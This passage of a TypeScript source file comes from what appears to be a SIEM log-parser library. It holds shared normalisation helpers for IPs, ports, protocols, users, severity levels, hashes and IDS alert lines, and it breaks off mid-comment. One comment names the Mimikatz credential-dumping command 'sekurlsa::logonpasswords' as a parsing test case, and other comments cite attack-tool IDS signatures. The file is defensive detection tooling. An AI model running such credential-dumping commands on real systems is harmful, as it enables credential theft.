// AUTO-SPLIT (mechanical) from server/logParsers.ts — shared types, helpers and
// single-writer memo state used by every parser pack and by the dispatch barrel.
// Declarations are byte-verbatim from the original file; only `export` was added.

import { firstDnsRcode, firstDnsRrType } from "../dnsRegistries";
import { cvssBaseScore, dnsQuestionName, usableSid } from "../ingestValueGuards";
import { addressOrCidr } from "../lib/ipAddress";

/**
 * ExSIEM Security Log Parser Library v0.2.3
 *
 * 25+ parsers covering every major security log format:
 *
 * STANDARDS:
 *   1.  CEF (Common Event Format) — ArcSight, McAfee, Symantec, many SIEMs
 *   2.  LEEF (Log Event Extended Format) — IBM QRadar
 *   3.  Syslog RFC 5424 (structured with PRI + SD)
 *   4.  Syslog RFC 3164 (BSD traditional)
 *
 * OPERATING SYSTEMS:
 *   5.  Linux auth.log / secure
 *   6.  Linux auditd
 *   7.  Windows Event Log (text/XML export, EventID mapping)
 *   8.  macOS Unified Log (log show output)
 *
 * WEB / PROXY:
 *   9.  Apache/Nginx access log (Combined Log Format)
 *  10.  HAProxy HTTP log
 *  11.  Squid proxy access log
 *
 * NETWORK / FIREWALL:
 *  12.  Palo Alto PAN-OS traffic/threat/system
 *  13.  Cisco IOS/ASA syslog
 *  14.  Fortinet (all products)
 *  15.  Checkpoint SmartConsole / LEA
 *  16.  iptables / nftables / UFW
 *
 * IDS / NDR:
 *  17.  Suricata EVE JSON
 *  18.  Zeek/Bro (conn.log, dns.log, http.log, files.log TSV)
 *  19.  Snort alert log
 *
 * CLOUD:
 *  20.  AWS CloudTrail
 *  21.  AWS VPC Flow Logs
 *  22.  Azure Activity / Diagnostic Logs
 *  23.  GCP Cloud Audit Logs
 *  24.  Cloudflare WAF / Firewall Events
 *
 * ENDPOINT / EDR:
 *  25.  CrowdStrike Falcon JSON
 *  26.  Microsoft Defender / 365
 *
 * INFRASTRUCTURE:
 *  27.  Docker / Kubernetes container logs
 *  28.  DNS server logs (BIND / Unbound)
 *  29.  DHCP server logs
 *  30.  PostgreSQL / MySQL audit logs
 *
 * All parsers return NormalizedLog or null (if the line doesn't match).
 * The master parseLogLine() function tries all parsers in priority order.
 *
 * #StumpIndustriesLLC;)
 */

// ── Shared Types ─────────────────────────────────────────────────────────────

export interface NormalizedLog {
  timestamp: Date | string;
  source: string;
  level: "error" | "warn" | "info" | "debug" | string;
  category: string;
  message: string;
  sourceIp?: string;
  destinationIp?: string;
  port?: number;
  /**
   * Which end `port` is, when the parser knows. A logon's IpPort is the
   * client's (source) port; a firewall's dport is the server's. Unset reads as
   * destination, which is what the normalizer always assumed — so a 4624's
   * IpPort was filed as destination.port in the document (F6/G2, 2026-10-14).
   * The typed `port` column is unchanged either way.
   */
  portIs?: "source" | "destination";
  protocol?: string;
  action?: string;
  user?: string;
  hostname?: string;
  application?: string;
  rawLine: string;
  parserUsed?: string;
  // IOCs extracted from the message — file hashes (md5/sha1/sha256), URLs,
  // CVE ids, email addresses. Populated post-parse by parseLogLine() so
  // every parser auto-benefits; IPs are intentionally NOT duplicated here
  // since they already land in sourceIp / destinationIp. Stored in
  // security_logs.iocs (text[]) so detection rules and threat-intel
  // enrichment can pivot on them without a LIKE scan of message.
  iocs?: string[];
  // Detection-engineering fields surfaced uniformly across every parser by the
  // centralized post-parse extractor (see _extractDetectionFields). Lets
  // correlation rules, BLADE, and ad-hoc ExQL queries pivot on Windows /
  // Sysmon EventID, process name, command line, parent process, HTTP status /
  // method / URL, user agent, file name / path, target-user (impersonation),
  // and MITRE technique ID without each of 100+ vendor parsers having to
  // plumb them through. Parsers may pre-populate to override the extractor.
  fields?: Record<string, string | number>;
}

// The boundary is `(?<!\d)(?<!\d\.)` … `(?!\d)(?!\.\d)` rather than `\b`,
// because `\b` fires against a dot: inside a dotted-decimal run LONGER than
// four parts it matched the first four and called them an address. An SNMP
// trap is the everyday case, and one OID produced three of them —
//
//   oid=1.3.6.1.4.1.9.9.41.1.2.3  ->  ["1.3.6.1", "4.1.9.9", "41.1.2.3"]
//
// — with `1.3.6.1` landing in `sourceIp`. That is the poisoning `safeIp` exists
// to prevent, arriving through the other door: a routable-looking address that
// belongs to no host, feeding threat-intel lookups, geo enrichment, watchlists
// and UEBA entity resolution. Network gear emits OIDs constantly.
//
// A four-part run is still an address wherever one can be: the guard rejects
// only a run that CONTINUES with another dotted number on either side. A
// sentence-final `from 10.0.0.5.` still matches, because what follows the dot
// is not a digit — which is why the lookahead is `(?!\.\d)` and not `(?!\.)`.
export const IP_RE = /(?<!\d)(?<!\d\.)(?:(?:25[0-5]|2[0-4]\d|[01]?\d?\d)\.){3}(?:25[0-5]|2[0-4]\d|[01]?\d?\d)(?!\d)(?!\.\d)/g;
// IPv6 — covers full (2001:0db8:85a3::8a2e:370:7334), compressed (2001:db8::1,
// ::1, fe80::), and link-local. The hard part is the leading group when the
// address starts with non-:: characters — e.g. `2001:db8::1`. We anchor on
// 'one or more hex:hex group plus optional ::' to avoid greedy backtracking
// matching only the tail.
export const IPV6_RE = /\b(?:(?:[0-9a-fA-F]{1,4}:)+(?::[0-9a-fA-F]{1,4})*(?:[0-9a-fA-F]{1,4})?|::[0-9a-fA-F:]{0,39})\b/g;

export function extractIPs(line: string): string[] {
  const v4 = line.match(IP_RE) || [];
  // IPv6: scan token by token, validate each via Node URL parser (works
  // for both bracketed [::1] and bare ::1 forms). Avoids the regex
  // complexity that kept truncating compressed forms like 2001:db8::1.
  const v6: string[] = [];
  // Match tokens that look like IPv6: hex+colon runs surrounded by
  // non-IPv6 chars. Use lookarounds instead of \b because \b doesn't
  // fire before/after ':' (which is what ::1 and 2001::1 need). The
  // boundary excludes ALL ASCII letters/digits (not just hex) so an
  // IPv6-shaped fragment embedded in a word is not mistaken for an
  // address — e.g. `sekurlsa::logonpasswords` must not yield `a::`
  // (which URL parses as the valid address 000a::). Real addresses in
  // logs are delimited by whitespace/brackets/quotes/=/, not letters.
  // Include '.' in the token class so an IPv6 address with a dotted-quad tail
  // (IPv4-mapped ::ffff:1.2.3.4, NAT64 64:ff9b::1.2.3.4, x:x::x:d.d.d.d) is
  // captured WHOLE. The old class stopped at the first '.', so those addresses
  // were truncated to a garbage fragment (::ffff:10) that still URL-parsed as a
  // valid v6 and was emitted as destinationIp by ~40 parsers. Strip a trailing
  // dot (sentence-final "fe80::1.") before validating.
  for (let tok of (line.match(/(?<![0-9A-Za-z:.])[0-9a-fA-F:.]{2,45}(?![0-9A-Za-z:])/g) ?? [])) {
    tok = tok.replace(/\.+$/, "");
    if (!tok.includes(":")) continue;
    if (tok.includes(":::")) continue;
    // Reject things that are clearly NOT IPv6: only digits+colons but
    // forms like 12:34:56 (clock), 1:1:1 (ratio) won't be valid IPv6.
    // The URL parser decides, in its bracketed form — asked with canParse, which
    // answers false where `new URL()` THROWS. Same parser, same verdict; but
    // nearly every log line carries a clock time, a clock time is a
    // colon-separated token, and so nearly every line that reached here raised
    // and caught an exception. Building that exception was HALF the cost of
    // parsing a line no vendor parser claims: 516 of 1,043 µs (2026-11-16).
    if (URL.canParse(`http://[${tok}]`)) v6.push(tok);
  }
  return [...v4, ...v6];
}

// v13 QA bug #8: real-world Palo Alto logs sometimes carry a "port" field
// of 2147483648 (an internal-use sentinel beyond the 32-bit signed max).
// Postgres `integer` column then rejected the entire batch insert with
// "value out of range for type integer", and EVERY log in that batch
// disappeared. Clamp to the legal 0..65535 TCP/UDP range — anything
// outside is non-meaningful for a port field anyway. Applied at every
// parser that extracts a port + at the writer as a belt-and-suspenders.
export function safePort(val: unknown): number | undefined {
  if (val === null || val === undefined || val === "") return undefined;
  let n: number;
  if (typeof val === "number") n = val;
  else {
    // `parseInt` reads a LEADING number and discards the rest, so a parser that
    // hands this an address stores its first octet as a port: "1.2.3" became 1,
    // "255.255.255.255" became 255 and "0.0.0.0" became 0. A port is an
    // integer and nothing else, so require the whole string to be one.
    const t = String(val).trim();
    if (!/^[+-]?\d{1,5}$/.test(t)) return undefined;
    n = parseInt(t, 10);
  }
  if (!Number.isFinite(n)) return undefined;
  // Port 0 is reserved and is never an endpoint. Firewalls and netflow
  // exporters write it for a flow that HAS no port — an ICMP ping, which is
  // exactly the corpus's SonicWall "Ping of death blocked" record — so storing
  // it as the destination port is a wrong value where an absent one is the
  // truth. It also groups every portless flow in the estate under one bucket.
  if (n < 1 || n > 65535) return undefined;
  return Math.trunc(n);
}

/**
 * Keep an IP field ONLY when it holds an actual address.
 *
 * source_ip / destination_ip are `text` columns, so a non-address passes into
 * storage silently and then poisons every IP-keyed feature at once: threat-intel
 * lookups, geo enrichment, IP correlation, UEBA entity resolution, watchlists.
 * Real examples the corpus audit surfaced: CloudTrail puts a SERVICE DNS NAME
 * ("ec2.amazonaws.com") in sourceIPAddress for service-initiated calls, and
 * Zeek's dhcp.log carries a MAC where conn.log has resp_h, so a positional read
 * wrote "00:0c:29:aa:bb:cc" into destinationIp.
 *
 * Accepts IPv4 (octets bounded), IPv6 (compressed or full) and an optional CIDR
 * suffix. A 6-group MAC has neither "::" nor 8 groups, so it is rejected.
 * Extract-less beats extract-wrong: dropping a bad value costs one empty field,
 * keeping it corrupts every downstream join on that address.
 */
// IANA protocol numbers a device may put in a `proto`/`protocol` field instead of
// a name. FortiGate writes proto=6, CEF and LEEF pass the number through, OPNsense
// emits IPv6 extension numbers. Storing the digits means a rule written
// `protocol=tcp` never matches that source at all.
export const _IANA_PROTO: Record<string, string> = {
  "0": "hopopt", "1": "icmp", "2": "igmp", "4": "ipv4", "6": "tcp", "8": "egp",
  "9": "igp", "17": "udp", "27": "rdp", "33": "dccp", "41": "ipv6", "43": "ipv6-route",
  "44": "ipv6-frag", "46": "rsvp", "47": "gre", "50": "esp", "51": "ah",
  "58": "ipv6-icmp", "59": "ipv6-nonxt", "60": "ipv6-opts", "88": "eigrp",
  "89": "ospf", "94": "ipip", "103": "pim", "112": "vrrp", "115": "l2tp",
  "132": "sctp", "136": "udplite", "137": "mpls-in-ip",
};

/**
 * Normalise a protocol field to ONE canonical spelling.
 *
 * The same protocol was being stored three ways — "tcp" (72 corpus lines), "TCP"
 * (28) and "Tcp" (1) — because each vendor writes it its own way and every parser
 * passed the raw token through. Suricata, AWS Network Firewall, Azure Firewall,
 * Zscaler, Sophos XG, Snort3, Defender, CEF and LEEF all emit uppercase, so a rule
 * written `protocol=tcp` silently missed every one of them. Numeric IANA values had
 * the same effect for FortiGate/CEF/LEEF/OPNsense.
 *
 * Case is folded, IANA numbers are resolved to their name, and an empty or unknown
 * numeric value becomes undefined rather than a meaningless digit string. Named
 * application protocols (http, ssh, radius, …) are kept — they are real information,
 * just lowercased so they compare consistently.
 */
/**
 * Protocol names this column may hold — a PASS-LIST, for the same reason
 * `_houseCategory` is one.
 *
 * `safeProto` accepted any string of 24 characters or less that was not a
 * placeholder, so the column that answers "what protocol" held whatever a
 * vendor happened to put in the field. Probed with 36 non-values, 25 were
 * accepted: `v1`, `x`, `{}`, `[]`, `true`, `false`, `(none)`, `NaN` (lowercased
 * to `nan`), `sslx1`, `logon-type-3`. Four of those are in the corpus today —
 * `v1` from two VPN parsers, `x` from Stamus, `sslx1` from FortiClient and
 * `logon-type-3` from Snare, which is a WINDOWS LOGON TYPE sitting in the
 * protocol column.
 *
 * The list is every name the IANA table already maps, plus the transport,
 * application-layer and OT protocol names the corpus actually carries. A name
 * nobody listed resolves to an EMPTY column rather than a wrong one, which is
 * the direction this guard exists to enforce — and the same trade the category
 * pass-list made: an unrecognised value falls through instead of being written
 * through.
 */
const _PROTO_NAMES = new Set<string>([
  ...Object.values(_IANA_PROTO),
  // Transport and network, including the spellings vendors use.
  "tcp", "udp", "icmp", "icmpv6", "icmp6", "igmp", "ip", "ipv4", "ipv6", "arp", "rarp",
  "gre", "esp", "ah", "sctp", "dccp", "ospf", "bgp", "rip", "eigrp", "vrrp", "hsrp",
  "l2tp", "pptp", "ipsec", "ike", "ikev1", "ikev2", "vxlan", "geneve", "mpls", "pim",
  "stp", "lacp", "cdp", "lldp", "tcp/udp", "ip-in-ip", "ipip", "quic",
  // Application layer, as vendors label a flow.
  "http", "https", "http/1.0", "http/1.1", "http/2.0", "http/2", "http/3", "spdy",
  "dns", "dnssec", "doh", "dot", "dhcp", "dhcpv6", "bootp", "ntp", "snmp", "syslog",
  "ftp", "ftps", "sftp", "tftp", "ssh", "telnet", "rlogin", "rsh",
  "smtp", "esmtp", "smtps", "submission", "pop", "pop3", "pop3s", "imap", "imaps",
  "ldap", "ldaps", "kerberos", "ntlm", "radius", "tacacs", "tacacs+", "diameter",
  "smb", "smb1", "smb2", "smb3", "cifs", "nfs", "afp", "iscsi", "webdav",
  "rdp", "vnc", "rfb", "x11", "ssl", "tls", "ssl/tls", "dtls", "sip", "rtp", "rtcp", "rtsp",
  "mysql", "mssql", "tds", "oracle", "tns", "postgres", "postgresql", "mongodb", "redis",
  "amqp", "mqtt", "kafka", "grpc", "soap", "rpc", "msrpc", "dcerpc", "wmi", "winrm",
  "nbns", "nbt", "netbios", "wins", "finger", "whois", "gopher", "irc", "xmpp",
  // OT and ICS, which the corpus carries from four products.
  "modbus", "modbus/tcp", "s7", "s7comm", "dnp3", "iec104", "iec-104", "bacnet",
  "profinet", "ethernet/ip", "cip", "opcua", "opc-ua", "goose", "mms", "hart",
]);
export function safeProto(val: unknown): string | undefined {
  if (typeof val === "number") {
    if (!Number.isFinite(val)) return undefined;
    // Protocol 0 is HOPOPT, an IPv6 extension header that no vendor means when
    // it writes `proto=0` — firewalls and netflow exporters write it for
    // "unspecified". Mapping it to a real protocol name was a confident wrong
    // value; an empty column says what the record said.
    if (val === 0) return undefined;
    return _IANA_PROTO[String(val)] ?? undefined;
  }
  if (typeof val !== "string") return undefined;
  const s = val.trim();
  if (!s) return undefined;
  if (/^\d+$/.test(s)) return s === "0" ? undefined : (_IANA_PROTO[s] ?? undefined);
  const lower = s.toLowerCase();
  if (_USER_PLACEHOLDER.test(lower)) return undefined;
  return _PROTO_NAMES.has(lower) ? lower : undefined;
}

export function safeIp(val: unknown): string | undefined {
  if (typeof val !== "string") return undefined;
  let s = val.trim();
  if (!s) return undefined;
  // IPv4-mapped IPv6 (`::ffff:10.0.0.1`, also `::ffff:0a00:0001`): what a
  // dual-stack Node/Java/Go/Kubernetes/Windows listener writes for a plain
  // IPv4 peer. The dotted tail failed the hex-only IPv6 test below, so CEF
  // `dst=`, Suricata `src_ip`, CloudTrail `sourceIPAddress`, VPC Flow and the
  // Windows JSON 4625 all lost the address — on exactly the sources that emit
  // it. Normalise to the bare IPv4 so IP-keyed thresholds, IOC matching,
  // GeoIP and UEBA see one address, whichever form the log used.
  const mapped = s.match(/^(?:\[)?::ffff:(\d{1,3}(?:\.\d{1,3}){3})(?:\])?(\/\d{1,2})?$/i);
  if (mapped) s = mapped[1] + (mapped[2] ?? "");
  // An IPv6 zone index — `fe80::1%12` on Windows, `fe80::1%eth0` on Linux and
  // network gear — is scope information about the LOCAL interface, not part of
  // the address. The hex-only test below rejects the `%`, so the whole address
  // was dropped rather than the zone: a Windows 4625 failed logon from a
  // link-local peer reached storage with NO source address at all, while the
  // very same address written in free text kept it, because the text path
  // matches the address and stops at the `%`. One of the highest-value records
  // a SIEM carries, losing its address on the structured path only.
  //
  // Stripped rather than preserved, for the reason the ::ffff: normalisation
  // above gives: `fe80::1%12`, `fe80::1%eth0` and `fe80::1` are one address,
  // and IP-keyed thresholds, IOC matching and UEBA must see them as one. The
  // zone names an interface on the emitting host and means nothing on any
  // other, so it cannot be a grouping key across a fleet.
  if (s.includes(":") && s.includes("%")) s = s.replace(/%[0-9A-Za-z._-]+/, "");
  // The standard grammar decides (audit 110 ING-07). The hand-written IPv6
  // test here was "hex and colons with a `::` somewhere", so `1::2::3` and
  // `1:2:3:4:5:6:7:8::` passed, and a prefix suffix was never read, so
  // `10.0.0.1/not-a-prefix` passed too. addressOrCidr is net.isIP on the
  // address and a numeric, in-range prefix length; the mapped/zone handling
  // above is unchanged. A well-formed CIDR is still returned here (a vendor
  // may log a rule's network) — the endpoint columns refuse it at the gate
  // and the shared merge (lib/ipAddress endpointIp).
  return addressOrCidr(s);
}

/**
 * Drop placeholder usernames.
 *
 * Vendors write "-", "N/A", "unknown", "null" and "" into a user field to mean
 * ABSENT. Passing those through invents an entity: UEBA builds a baseline for a
 * user called "N/A", watchlists can match it, and "who did this" answers with a
 * placeholder instead of admitting it does not know. Found on real Palo Alto,
 * FortiGate, Hillstone and Keycloak lines in the corpus audit.
 */
/**
 * The machine out of an endpoint that names more than the machine.
 *
 * Two shapes reach the asset column carrying something that is not part of a
 * host's name, and both split one machine into several:
 *
 *   Prometheus/Loki `instance`   pay-worker-14:3100   the scrape TARGET
 *   WALLIX Bastion  `target`     root@db01.internal   the account being assumed
 *
 * The port belongs to an exporter, not a host: the same box scraped on `:3100`
 * and `:9100` becomes two assets, and neither joins to the syslog records that
 * name it `pay-worker-14` — which the corpus holds, under authlog, for that
 * exact machine. The `user@` prefix is worse on a bastion, where the whole
 * point of the record is which privileged account was assumed on which host:
 * `root@db01.internal` and `dba@db01.internal` are one server, filed as two.
 *
 * A bare IPv6 address is left alone. `fe80::1` is all colons and no port, so
 * the port is stripped only when what remains carries no colon of its own;
 * the bracketed form Prometheus writes, `[::1]:3100`, is unwrapped explicitly.
 */
export function hostOnly(val: unknown): string | undefined {
  if (typeof val !== "string") return undefined;
  let s = val.trim();
  if (!s) return undefined;
  const at = s.lastIndexOf("@");
  if (at > 0 && at < s.length - 1) s = s.slice(at + 1);
  const bracketed = s.match(/^\[([0-9A-Fa-f:.]+)\](?::\d{1,5})?$/);
  if (bracketed) return bracketed[1];
  const withPort = s.match(/^([^:]+):(\d{1,5})$/);
  if (withPort) s = withPort[1];
  return s || undefined;
}

// …plus the shapes that are not a name at all: an empty JS object or array
// stringified into the field (`{}`, `[]`, `[object Object]`), a NaN, an ellipsis,
// and a pair of quotes with nothing between them. No account is called any of
// these, and each one groups as its own principal if it reaches the column.
// None appear in the corpus; this closes the class rather than a known loss.
export const _USER_PLACEHOLDER = /^(?:-+|n\/?a|null|none|unknown|undefined|nil|\?+|\*+|empty|<none>|not_available|\{\}|\[\]|\[object Object\]|nan|\.{2,}|""|''|``)$/i;
export function safeUser(val: unknown): string | undefined {
  if (typeof val !== "string") return undefined;
  const s = val.trim();
  if (!s || _USER_PLACEHOLDER.test(s)) return undefined;
  // A Windows domain name cannot contain a backslash, so `CORP\\jdoe` is never
  // a principal — it is an escaping artifact picked up somewhere in transport.
  // But it is a DIFFERENT STRING from `CORP\jdoe`, so the same person lands in
  // storage under two identities: a rule grouped by user counts one principal
  // as two and neither half reaches its threshold, and a search for the account
  // returns half its activity.
  //
  // Eight parsers across unrelated vendors produce it on the corpus — Cortex XDR
  // over CEF and over LEEF, SentinelOne, McAfee ePO, McAfee ENS, ESET, Windows
  // Defender and Cisco ISE — so it is not one source's quirk. Collapsing runs of
  // backslashes to one cannot lose a valid user, because no valid user has two.
  return s.replace(/\\{2,}/g, "\\");
}

// Coerce a JSON field to a clean string for our normalized fields. Used by
// the generic JSON fallback because many ECS-shaped payloads put OBJECTS
// where we expect primitives — `user: {name, roles}`, `host: {name, ip}`,
// `source: {ip, port}` — and stashing the object into `source` / `user`
// breaks the writer downstream. Return undefined for non-string values so
// the `||` chain falls through to the next candidate.
export function _str(v: unknown): string | undefined {
  if (typeof v === "string") return v;
  if (typeof v === "number" || typeof v === "boolean") return String(v);
  return undefined;
}

/**
 * Azure's localizable-string shape, flattened to the value a rule can match.
 *
 * The Activity Log is exported two ways and they do not agree on the type of
 * their own fields. The diagnostic stream (Event Hub / Log Analytics) writes
 * plain strings; the Azure Monitor REST API and `az monitor activity-log list`
 * — the collection path an estate without an Event Hub actually uses — wrap
 * `operationName`, `category`, `status`, `subStatus` and `resourceProviderName`
 * each as `{ value, localizedValue }`.
 *
 * Nothing in the parser layer knew that. `parseAzureBlobJson` called
 * `category.startsWith("Storage")` on the object and THREW, which is not a
 * quiet mis-parse: the throw unwound the whole Azure chain, the dispatcher's
 * catch fell back to the generic JSON reader, and every Activity Log record
 * collected that way arrived with `category: "application"`, no user, no
 * action, and the raw document as its message. The Azure control-plane rules —
 * role assignment written, NSG rule deleted, Key Vault updated — matched
 * nothing on it.
 *
 * Prefer `value` over `localizedValue`: `value` is the invariant machine name
 * the rules are written against (`Microsoft.Authorization/roleAssignments/write`),
 * while `localizedValue` is display text that changes with the caller's locale
 * — matching on it would make detection depend on the language of whoever
 * pulled the logs.
 */
export function azureText(v: unknown): string {
  if (typeof v === "string") return v;
  if (typeof v === "number" || typeof v === "boolean") return String(v);
  if (v && typeof v === "object") {
    const o = v as Record<string, unknown>;
    if (typeof o.value === "string") return o.value;
    if (typeof o.localizedValue === "string") return o.localizedValue;
  }
  return "";
}

export function normalizeLevel(level: unknown): "error" | "warn" | "info" | "debug" {
  // Coerce first, exactly as normalizeAction does. The parameter was typed
  // `string` and callers pass `obj.severity` straight through — but severity is
  // a NUMBER in a large share of vendor exports, and `(3).toLowerCase()` throws.
  // That throw did not lose a field: the whole ~3,000-parser JSON chain lives in
  // one try, so one numeric severity discarded the entire record to `raw`
  // (source=unknown, level=info, category=raw) AND skipped every parser after
  // the one that threw. A type-fuzz over the JSON corpus — 40,325 probes, one
  // leaf field at a time — traced 118 discard sites across 105 parsers back
  // here. A Sophos Central ransomware CLEANUP whose `severity` arrived as 3
  // rather than "3" lost its vendor, its level, its host and every field.
  //
  // Numbers are stringified rather than dropped, because the regexes below
  // already understand the CEF numeric scale ("10"|"9"|"8" → error) — a numeric
  // severity is meaningful input, not junk.
  //
  // CEF only, and the distinction matters: this comment used to say
  // "CEF/syslog", but SYSLOG severity runs the other way. On the CEF scale
  // higher is worse, so 0 reads as debug and 10 as error, which is what happens
  // here. On the syslog scale 0 is an EMERGENCY and 7 is debug, so the same
  // mapping would invert it. A bare number carries no scale, and CEF's
  // direction is the right default for one — but a field DEFINED as a syslog
  // code must not come through here. `log.syslog.severity.code` is mapped
  // explicitly in jsonFallbackFields for exactly that reason, and the
  // syslog3164 parser decodes the PRI itself.
  const raw = level == null ? ""
    : typeof level === "string" ? level
    : typeof level === "number" || typeof level === "boolean" ? String(level)
    : Array.isArray(level) ? String(level.find(v => typeof v === "string" || typeof v === "number") ?? "")
    : "";
  const l = raw.toLowerCase();
  // Include the full-word forms (emergency/notification) alongside the abbrevs —
  // the anchored regex otherwise let a vendor's HIGHEST-severity "emergency" fall
  // through to the default "info", below the routine "warn" floor.
  // `panic` (Go/kernel/app fatal) is top-severity → error. The Go normalizeLevel
  // (parser.go) already maps panic → error; keep the two in lockstep so a `level=panic`
  // line is not `error` in the Go firehose but `info` in Node.
  // `severe`, `disaster` and `blocker` are each a VENDOR'S TOP severity, and each
  // fell through to the default "info" — the same failure the two notes below
  // describe, found a third time. They are not obscure: `Severe` is the highest
  // band Microsoft Defender assigns a threat (Low/Moderate/High/Severe) and what
  // Symantec Endpoint Protection calls its worst; `Disaster` is Zabbix's top
  // trigger severity (…/Warning/Average/High/Disaster); `Blocker` is SonarQube's
  // (Blocker/Critical/Major/Minor/Info).
  //
  // That these belong at `error` is not this function's opinion — it is the
  // answer four shipped parsers already reached on their own, each having had to
  // special-case the word BECAUSE the shared function did not know it:
  // windows-defender-text and the Defender branch of `windows` (Severe),
  // zabbix-json (Disaster), sonarqube-json (BLOCKER). The cost of the gap is
  // visible as a contradiction inside the tree: `sonarqube-json` grades a
  // BLOCKER SQL-injection finding `error` while `parseSonarQubeB316Syslog`
  // grades the same product's same finding `info`, purely by which transport it
  // arrived on. 1097 parsers route their vendor's severity through here.
  if (/^(emerg|emergency|alert|crit|critical|error|err|fatal|panic|severe|disaster|blocker|10|9|8)$/.test(l)) return "error";
  // `very-high` is the TOP CEF/ArcSight string severity (above `high`); without it
  // the highest string severity fell through to the default "info", below the warn
  // floor — exactly the class this function guards against. The Go normalizeLevel
  // (parser.go) already maps very-high → warn; keep the two in lockstep so a
  // Very-High CEF/LEEF line is not `warn` in the Go firehose but `info` in Node.
  // `major`, `important` and `average` are the SECOND tier of three scales that
  // are not the CEF one, so none of them were spelled `high` and all three sat at
  // "info" — below the routine warn floor, and below `warning`, which every one
  // of those scales ranks BENEATH them:
  //   · ITU-T X.733 (Critical/Major/Minor/Warning/Indeterminate) — the alarm
  //     severity of essentially every network, OT and NMS platform, and also
  //     SonarQube's third band.
  //   · Microsoft and Red Hat security ratings (Critical/Important/Moderate/Low).
  //   · Zabbix (…/Warning/Average/High/Disaster), where Average sits above Warning.
  // All three are the same tier `high` occupies, so they take the same level.
  //
  // `minor` is deliberately NOT added and stays at "info". X.733 has five bands
  // and this function has four, so one boundary has to fold; folding it at the
  // bottom loses less than promoting a Minor alarm to the same level as a Major
  // one. It is the one place this mapping is knowingly lossy.
  if (/^(warn|warning|notice|notification|high|very-high|major|important|average|7|6|5|4)$/.test(l)) return "warn";
  if (/^(debug|trace|verbose|0|1)$/.test(l)) return "debug";
  return "info";
}

/**
 * Pull file hashes out of a raw event and return them as typed IOC strings.
 *
 * `iocs` is a persisted text[] column read by ExQL search, the attack-chain
 * predictor and the AI analysis path, so a hash that never reaches it cannot be
 * pivoted on, searched for, or matched against threat intel. The CrowdStrike
 * Falcon parser already did this; Defender, SentinelOne, Carbon Black, Cortex XDR
 * and Cylance each extracted a process hash from the vendor payload and then threw
 * it away (found by tools/audit-parser-fidelity.ts). EDR is where hashes matter
 * most, so the inconsistency cost exactly the sources it could least afford.
 *
 * Length identifies the algorithm — 64 sha256, 40 sha1, 32 md5 — which is how the
 * Falcon parser already labels them, so the emitted form is identical.
 */
export function extractHashIocs(raw: string, max = 6): string[] | undefined {
  const out: string[] = [];
  const seen = new Set<string>();
  const re = /\b([0-9a-fA-F]{64}|[0-9a-fA-F]{40}|[0-9a-fA-F]{32})\b/g;
  let m: RegExpExecArray | null;
  while ((m = re.exec(raw)) && out.length < max) {
    const h = m[1].toLowerCase();
    // All-digit runs of these lengths are far more likely to be an id or a
    // timestamp concatenation than a hash; requiring a hex letter avoids
    // manufacturing IOCs out of numeric fields.
    if (!/[a-f]/.test(h)) continue;
    if (seen.has(h)) continue;
    seen.add(h);
    out.push(`${h.length === 64 ? "sha256" : h.length === 40 ? "sha1" : "md5"}:${h}`);
  }
  return out.length ? out : undefined;
}

/**
 * XML character-reference decoding for the Windows/Sysmon EVTX XML renderings.
 *
 * Everything Windows writes into `<Data Name='…'>` is XML text content, so the
 * five predefined entities and numeric references are what reach the wire. A
 * command line is where this bites: `cmd /c "a" && b` is transmitted as
 * `cmd /c &quot;a&quot; &amp;&amp; b`, and undecoded it reaches `message` —
 * which 1412 of the 1440 shipped rule conditions read — still spelled that way.
 * No rule written against a command line matches it.
 *
 * Decoding is done in ONE pass, which is not a micro-optimisation. Chained
 * `.replace(/&amp;/g,"&").replace(/&lt;/g,"<")…` decodes its own output: a value
 * whose real text is the literal `&lt;script&gt;` is escaped by a conforming
 * producer as `&amp;lt;script&amp;gt;`, the first replace turns that into
 * `&lt;script&gt;`, and the next turns it into `<script>` — text the source
 * never contained, minted at parse time and stored as if the host had logged it.
 * A single pass consumes each reference once and stops.
 *
 * Numeric references are bounded to a real Unicode scalar: Windows renders an
 * embedded CRLF as `&#xD;&#xA;`, and a malformed or out-of-range reference is
 * left as written rather than throwing out of String.fromCodePoint.
 */
const _XML_ENTITY = /&(?:amp|lt|gt|quot|apos|#(?:[Xx][0-9A-Fa-f]{1,6}|[0-9]{1,7}));/g;
const _XML_NAMED: Record<string, string> = {
  "&amp;": "&", "&lt;": "<", "&gt;": ">", "&quot;": '"', "&apos;": "'",
};
export function decodeXmlEntities(v: string): string {
  if (!v || v.indexOf("&") === -1) return v;
  return v.replace(_XML_ENTITY, (m) => {
    const named = _XML_NAMED[m];
    if (named !== undefined) return named;
    const digits = m.slice(2, -1);
    const cp = /^[Xx]/.test(digits)
      ? parseInt(digits.slice(1), 16)
      : parseInt(digits, 10);
    // Surrogate halves and out-of-range scalars are not decodable text.
    if (!Number.isFinite(cp) || cp <= 0 || cp > 0x10ffff || (cp >= 0xd800 && cp <= 0xdfff)) return m;
    return String.fromCodePoint(cp);
  });
}

/**
 * Is this line a network IDS alert (Snort/Suricata fast-alert grammar)?
 *
 * An IDS signature NAMES the thing it detects, and the names are tool names:
 * "ET TROJAN Possible Metasploit Payload Common Construct Bind_API", "ET SCAN
 * Nmap Scripting Engine User-Agent", "ET SCAN Nikto Web App Scan". Three
 * parsers keyed on those tool names therefore claimed the IDS alert ABOUT the
 * tool as if it were the tool's own log — parseMetasploit, parseNmapText and
 * parseNikto, verified by calling each directly on a Suricata syslog alert.
 *
 * The damage is not a mis-labelled vendor. parseMetasploit composes its message
 * from its own template (`[Metasploit] module= target= result=`), so a Priority-1
 * IDS detection of a bind-shell payload was replaced by a sentence no device
 * wrote, graded `info`, and had `sourceIp` set from a `target=` that the alert
 * never contained. That is the same class the bare-`msf` gate was tightened for.
 *
 * The grammar tested here is the alert envelope, not the signature text: a
 * `gid:sid:rev` triple in brackets, or Snort's `[Classification: …]` /
 * `[Priority: N]` fields. None of the three products emits any of them.
 */
export function _isIdsAlertLine(line: string): boolean {
  return /\[\d{1,3}:\d{1,7}:\d{1,4}\]/.test(line)
    || /\[Classification:\s/i.test(line)
    || /\[Priority:\s*\d/i.test(line);
}

/**
 * CEF extension-value unescaping.
 *
 * The CEF spec escapes `\` as `\\` and `=` as `\=` inside extension VALUES, for
 * the same reason it escapes `|` in the header: `=` is the key/value separator,
 * so a value that contains one has to hide it. `parseCEF` already unescaped the
 * header — `unescapeHeader` is right there — and never unescaped the extension,
 * so a spec-conforming emitter's values arrived doubled. Measured on the corpus:
 * nine CEF records, `fields.filePath` = `C:\\Downloads\\setup.exe` and a
